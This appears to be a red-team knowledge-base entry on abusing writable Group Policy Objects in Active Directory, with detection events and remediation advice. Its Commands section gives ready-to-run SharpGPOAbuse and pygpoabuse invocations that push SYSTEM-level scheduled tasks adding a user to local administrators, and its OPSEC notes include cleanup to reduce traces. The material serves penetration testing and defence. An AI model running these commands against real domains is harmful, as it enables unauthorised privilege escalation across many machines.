---
id: AD-GPO-ABUSE
title: "GPO Abuse for Code Execution"
category: active-directory
attack: ["T1484.001", "T1053.005"]
platforms: ["windows", "linux", "ad"]
tags: ["gpo", "group-policy", "sysvol", "scheduled-task", "privesc"]
tools: ["pygpoabuse", "sharpgpoabuse", "powerview", "netexec", "bloodhound"]
risk: high
---
# GPO Abuse for Code Execution

> **ATT&CK:** T1484.001, T1053.005 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** high

## Overview

A principal with write access to a Group Policy Object (WriteProperty/WriteDacl/GenericWrite/GenericAll), or who can edit an OU's gPLink, can push a malicious immediate scheduled task to every computer or user in the policy's scope. The task runs as SYSTEM on in-scope machines (or in each user's context), giving code execution and privilege escalation across potentially hundreds of hosts. BloodHound surfaces these as GPO-control edges and they appear regularly through over-delegated help-desk or GPO-admin groups.

## Commands

```bash
# PowerView: list GPOs and the OUs they are linked to.
Get-DomainGPO | select displayname,name ; Get-DomainOU | select name,gplink
# Find principals with write access to GPOs (the GenericWrite/GPO-control edge in BloodHound).
Get-DomainObjectAcl -SearchBase 'CN=Policies,CN=System,DC=<DC>,DC=<DC>' -ResolveGUIDs | ? {$_.ActiveDirectoryRights -match 'WriteProperty|GenericWrite|GenericAll|WriteDacl'}
# Add an immediate scheduled task that runs as SYSTEM on every computer the GPO applies to.
SharpGPOAbuse.exe --AddComputerTask --TaskName "Update" --Author '<DOMAIN>\<USER>' --Command "cmd.exe" --Arguments "/c net localgroup administrators <USER> /add" --GPOName "<GPO_NAME>"
# Run a task in the context of each user the GPO targets.
SharpGPOAbuse.exe --AddUserTask --TaskName "Debug" --Author '<DOMAIN>\<USER>' --Command "cmd.exe" --Arguments "/c <COMMAND>" --GPOName "<GPO_NAME>"
# Linux-side GPO abuse: inject an immediate scheduled task into the GPO's SYSVOL files and bump the version number.
pygpoabuse.py <DOMAIN>/<USER>:'<PASSWORD>' -gpo-id <GPO_GUID> -command 'net localgroup administrators <USER> /add' -taskname "Update"
# On a controlled in-scope host, apply the policy now; otherwise it lands at the next refresh (~90 min) or reboot - it cannot be forced on remote hosts without access.
gpupdate /force
```

## Detection & OPSEC

GPO edits write to SYSVOL (\\<domain>\SYSVOL\...\Policies\{GUID}\), creating a ScheduledTasks.xml and bumping the version in GPT.INI / gPCMachineExtensionNames. This generates events 5136/5137 (directory object modified/created) on the GPO and file-creation events on the DC's SYSVOL; at apply time clients log 4698 (scheduled task created) and 4688/Sysmon ProcessCreate for the payload running as SYSTEM or the user. Because a linked GPO can hit every object in an OU, the blast radius and telemetry can be large - scope tightly and remove the immediate task after it fires. Defender for Identity flags suspicious GPO modification.

## Remediation

Restrict who can edit GPOs: review and remove WriteProperty/WriteDacl/GenericWrite/GenericAll on GPO objects (CN=Policies) and WriteProperty on OU gPLink attributes for all non-Tier-0 principals - these are the BloodHound GPO-control edges. Enforce admin tiering so only domain admins manage Tier-0 policies, and minimise the accounts delegated 'Edit settings' in GPMC. Enable SYSVOL and directory-object change auditing, alert on 5136/5137 against GPO objects and on unexpected ScheduledTasks.xml in SYSVOL, baseline GPO version numbers, and use GPO backup/change-control comparison to catch unauthorized edits.

## References

- https://attack.mitre.org/techniques/T1484/001/
- https://www.thehacker.recipes/ad/movement/group-policies
- https://wald0.com/?p=179

